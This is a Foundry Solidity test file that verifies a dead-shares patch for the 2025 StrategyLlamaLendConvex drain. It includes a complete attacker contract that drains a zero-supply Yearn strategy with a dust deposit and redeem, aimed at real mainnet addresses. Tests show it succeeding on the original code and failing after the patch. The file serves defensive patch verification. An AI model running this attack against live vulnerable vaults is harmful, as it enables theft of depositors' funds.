// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the StrategyLlamaLendConvex (Jul 2025) drain.
//
// At the fork block the strategy's effective supply is 0 (its ~2,106 raw shares are all
// strategy-held profit-lock shares that have fully unlocked, and totalSupply() subtracts
// them) but it still books 563.22 crvUSD in totalAssets. The shared Yearn
// TokenizedStrategy implementation priced shares at 1:1 whenever the supply was 0, so a
// dust deposit minted the only shares and redeemed them for everything.
//
// The fix (patch/fix.diff), the intent of Yearn's later v3.1.0 fix (dead shares for
// assets with no shares against them): deposit(), mint() and report() first call
// `_mintDeadShares()`, which mints shares at PPS = 1 to 0x...dEaD for assets booked
// while the effective supply is 0. The orphaned assets stay with those dead shares;
// new deposits are priced at PPS = 1 against them and get only what they pay for.
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// implementation's exact settings, immutables carried over (built by crypto-training's
// scripts/build-poc-patch.mjs); it is the same code the EVM Playground runs in
// "Patched" mode. The strategy delegatecalls into that implementation, so etching it
// patches the strategy.
//
// Run offline: _shared/run_poc.sh 2025-07-StrategyLlamaLendConvex_exp -vv

address constant STRATEGY = 0x75b7DB3e11138134fe4744553b5e5e3D6546d289;
address constant TOKENIZED_STRATEGY_IMPL = 0xD377919FA87120584B21279a491F82D5265A139c;
address constant CONVEX_REWARDS = 0x6095EC5De7acA5e8938F4ED92E1F868Cab243f5E;
address constant CRVUSD_TOKEN = 0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E;
address constant USDC_TOKEN = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant UNISWAP_V3_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
address constant CRVUSD_USDC_CURVE_POOL = 0x4DEcE678ceceb27446b35C672dC7d61F30bAD69E;

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IStrategy {
    function deposit(uint256 assets, address receiver) external returns (uint256 shares);
    function mint(uint256 shares, address receiver) external returns (uint256 assets);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
}

interface ICurveStableSwapMin {
    function exchange(int128 i, int128 j, uint256 dx, uint256 minDy) external returns (uint256);
}

interface IUniV3RouterMin {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

/// The attack from test/StrategyLlamaLendConvex_exp.sol (run inline there), moved into
/// its own contract so it can run against both versions.
contract StrategyDrainAttacker {
    function run() external {
        uint256 seedUsdc = IERC20Min(USDC_TOKEN).balanceOf(address(this));

        IERC20Min(USDC_TOKEN).approve(UNISWAP_V3_ROUTER, seedUsdc);
        uint256 crvUsdSeed = IUniV3RouterMin(UNISWAP_V3_ROUTER).exactInputSingle(
            IUniV3RouterMin.ExactInputSingleParams({
                tokenIn: USDC_TOKEN,
                tokenOut: CRVUSD_TOKEN,
                fee: 3000,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: seedUsdc,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );

        IERC20Min(CRVUSD_TOKEN).approve(STRATEGY, crvUsdSeed);
        uint256 strategyShares = IStrategy(STRATEGY).deposit(crvUsdSeed, address(this));

        IStrategy(STRATEGY).redeem(strategyShares, address(this), address(this));
        uint256 crvUsdRedeemed = IERC20Min(CRVUSD_TOKEN).balanceOf(address(this));

        IERC20Min(CRVUSD_TOKEN).approve(CRVUSD_USDC_CURVE_POOL, crvUsdRedeemed);
        ICurveStableSwapMin(CRVUSD_USDC_CURVE_POOL).exchange(1, 0, crvUsdRedeemed, 0);
    }
}

contract StrategyLlamaLendConvexPatchTest is Test {
    uint256 constant SEED_USDC = 124; // 124 wei of USDC, as in the PoC
    address constant DEAD = 0x000000000000000000000000000000000000dEaD;
    string constant PATCHED_RUNTIME = "patch/runtime/0xd377919fa87120584b21279a491f82d5265a139c.hex";

    IStrategy constant strategy = IStrategy(STRATEGY);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_929_492);
        vm.label(STRATEGY, "StrategyLlamaLendConvex");
        vm.label(TOKENIZED_STRATEGY_IMPL, "TokenizedStrategy Implementation");
        vm.label(CRVUSD_TOKEN, "crvUSD");
        vm.label(USDC_TOKEN, "USDC");
    }

    function _applyPatch() internal {
        vm.etch(TOKENIZED_STRATEGY_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (StrategyDrainAttacker attacker) {
        attacker = new StrategyDrainAttacker();
        deal(USDC_TOKEN, address(attacker), SEED_USDC);
    }

    function _staked() internal view returns (uint256) {
        return IERC20Min(CONVEX_REWARDS).balanceOf(STRATEGY);
    }

    function _crvUsd(address who) internal view returns (uint256) {
        return IERC20Min(CRVUSD_TOKEN).balanceOf(who);
    }

    /// The precondition, read from the fork: no effective shares, but 563.22 crvUSD of assets.
    function _logState(string memory tag) internal {
        emit log_named_uint(string.concat(tag, ": strategy totalSupply"), strategy.totalSupply());
        emit log_named_decimal_uint(string.concat(tag, ": strategy totalAssets (crvUSD)"), strategy.totalAssets(), 18);
    }

    /// Control: the unpatched strategy pays its whole book to a dust depositor.
    function test_vulnerable_dustDepositDrainsStrategy() public {
        _logState("vulnerable before");
        assertEq(strategy.totalSupply(), 0, "precondition: no effective shares");
        assertGt(strategy.totalAssets(), 500e18, "precondition: assets left with no shares");

        uint256 assetsBefore = strategy.totalAssets();
        StrategyDrainAttacker attacker = _newAttacker();
        attacker.run();

        uint256 usdcAfter = IERC20Min(USDC_TOKEN).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC after", usdcAfter, 6);
        emit log_named_decimal_uint("vulnerable: strategy totalAssets after", strategy.totalAssets(), 18);
        assertGt(usdcAfter, SEED_USDC + 500e6, "vulnerable strategy should be drained");
        assertLt(strategy.totalAssets(), assetsBefore / 1000, "strategy book emptied");
    }

    /// Same attack on the patched code: the orphaned assets go to dead shares first, the
    /// dust deposit buys dust shares, and the redeem returns only the dust.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _logState("patched before");
        uint256 assetsBefore = strategy.totalAssets();
        uint256 stakedBefore = _staked();
        StrategyDrainAttacker attacker = _newAttacker();

        attacker.run();

        uint256 usdcAfter = IERC20Min(USDC_TOKEN).balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: attacker USDC after", usdcAfter, 6);
        emit log_named_decimal_uint("patched: strategy totalAssets after", strategy.totalAssets(), 18);
        emit log_named_decimal_uint("patched: dead shares", strategy.balanceOf(DEAD), 18);
        emit log_named_decimal_uint("patched: Convex stake before", stakedBefore, 18);
        emit log_named_decimal_uint("patched: Convex stake after", _staked(), 18);
        assertLe(usdcAfter, SEED_USDC, "attacker gains nothing");
        assertEq(strategy.balanceOf(DEAD), assetsBefore, "orphaned assets locked in dead shares at PPS = 1");
        assertEq(strategy.totalSupply(), assetsBefore, "only the dead shares remain");
        assertGe(strategy.totalAssets(), assetsBefore, "strategy book not drained");
        assertGe(_staked(), stakedBefore * 999_999 / 1_000_000, "Convex stake kept");
    }

    /// The other entry point into the same price: mint() charges 1 crvUSD per share
    /// against the dead shares, so the shares the attacker got for dust cost full price.
    function test_patched_mintPricedAgainstDeadShares() public {
        _applyPatch();
        uint256 assetsBefore = strategy.totalAssets();
        address minter = makeAddr("minter");
        deal(CRVUSD_TOKEN, minter, 1e18);
        vm.startPrank(minter);
        IERC20Min(CRVUSD_TOKEN).approve(STRATEGY, type(uint256).max);
        uint256 paid = strategy.mint(123_411_030_236_456, minter);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: crvUSD paid for 123411030236456 shares", paid, 18);
        assertEq(paid, 123_411_030_236_456, "shares cost 1 crvUSD wei each");
        assertEq(strategy.balanceOf(DEAD), assetsBefore, "dead shares hold the orphaned assets");
        assertApproxEqAbs(strategy.convertToAssets(123_411_030_236_456), paid, 1, "minter's claim = what it paid");
    }

    /// Honest users on the real fork state: deposits are priced at PPS = 1 against the
    /// dead shares, and redeeming returns the deposit, not a share of the orphaned assets.
    function test_patched_depositsAndRedeemsWork() public {
        _applyPatch();
        uint256 assetsBefore = strategy.totalAssets();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(CRVUSD_TOKEN, alice, 1_000e18);
        deal(CRVUSD_TOKEN, bob, 500e18);

        vm.startPrank(alice);
        IERC20Min(CRVUSD_TOKEN).approve(STRATEGY, type(uint256).max);
        uint256 aliceShares = strategy.deposit(1_000e18, alice);
        vm.stopPrank();
        assertEq(aliceShares, 1_000e18, "first deposit priced at PPS = 1");
        assertEq(strategy.balanceOf(DEAD), assetsBefore, "orphaned assets went to dead shares");

        vm.startPrank(bob);
        IERC20Min(CRVUSD_TOKEN).approve(STRATEGY, type(uint256).max);
        uint256 bobShares = strategy.deposit(500e18, bob);
        vm.stopPrank();
        assertEq(bobShares, 500e18, "second deposit priced at the same PPS");
        assertEq(strategy.totalAssets(), assetsBefore + 1_500e18, "both deposits booked");

        vm.prank(alice);
        uint256 aliceOut = strategy.redeem(aliceShares, alice, alice);
        emit log_named_decimal_uint("patched: alice deposited 1000, redeemed (crvUSD)", aliceOut, 18);
        assertApproxEqRel(aliceOut, 1_000e18, 1e14, "alice gets her deposit back (0.01%)");
        assertEq(_crvUsd(alice), aliceOut);
        assertApproxEqAbs(strategy.convertToAssets(bobShares), 500e18, 1e12, "bob's claim intact");
    }

    /// report() at zero supply would otherwise lock new profit shares at PPS = 1 against
    /// the orphaned assets; once they unlock, a dust depositor owns everything again.
    /// At the fork block profitMaxUnlockTime is 0, and report() then divides by zero in
    /// both versions (the strategy holds unlocked shares but locks none), so management
    /// first turns profit locking back on (10 days, the usual Yearn setting).
    function _reportThenDustDepositAndRedeem() internal returns (uint256 gained) {
        emit log_named_uint("fork profitMaxUnlockTime", IStrategyRoles(STRATEGY).profitMaxUnlockTime());
        vm.prank(IStrategyRoles(STRATEGY).management());
        IStrategyRoles(STRATEGY).setProfitMaxUnlockTime(10 days);
        vm.prank(IStrategyRoles(STRATEGY).keeper());
        (uint256 profit,) = IStrategyRoles(STRATEGY).report();
        emit log_named_decimal_uint("report: profit (crvUSD)", profit, 18);

        address dust = makeAddr("dust");
        deal(CRVUSD_TOKEN, dust, 1e14);
        vm.startPrank(dust);
        IERC20Min(CRVUSD_TOKEN).approve(STRATEGY, type(uint256).max);
        uint256 shares = strategy.deposit(1e14, dust);
        vm.stopPrank();

        skip(IStrategyRoles(STRATEGY).profitMaxUnlockTime() + 1);
        vm.prank(dust);
        strategy.redeem(shares, dust, dust);
        gained = _crvUsd(dust);
    }

    /// Control for the report() path on the original code.
    function test_vulnerable_reportAtZeroSupplyStillDrainable() public {
        uint256 gained = _reportThenDustDepositAndRedeem();
        emit log_named_decimal_uint("vulnerable: dust depositor (0.0001 crvUSD) gets after report + unlock", gained, 18);
        assertGt(gained, 500e18, "dust depositor takes the orphaned assets");
    }

    /// Patched: report() mints the dead shares first, so the dust depositor only gets its
    /// deposit back plus its pro-rata share of the unlocked profit (like the dead shares).
    function test_patched_reportKeepsOrphanedAssetsDead() public {
        _applyPatch();
        uint256 assetsBefore = strategy.totalAssets();
        uint256 gained = _reportThenDustDepositAndRedeem();
        emit log_named_decimal_uint("patched: dust depositor (0.0001 crvUSD) gets after report + unlock", gained, 18);
        assertEq(strategy.balanceOf(DEAD), assetsBefore, "report minted the dead shares");
        assertLt(gained, 2e14, "dust depositor gets back about its dust");
    }
}

interface IStrategyRoles {
    function keeper() external view returns (address);
    function management() external view returns (address);
    function setProfitMaxUnlockTime(uint256) external;
    function report() external returns (uint256 profit, uint256 loss);
    function profitMaxUnlockTime() external view returns (uint256);
}
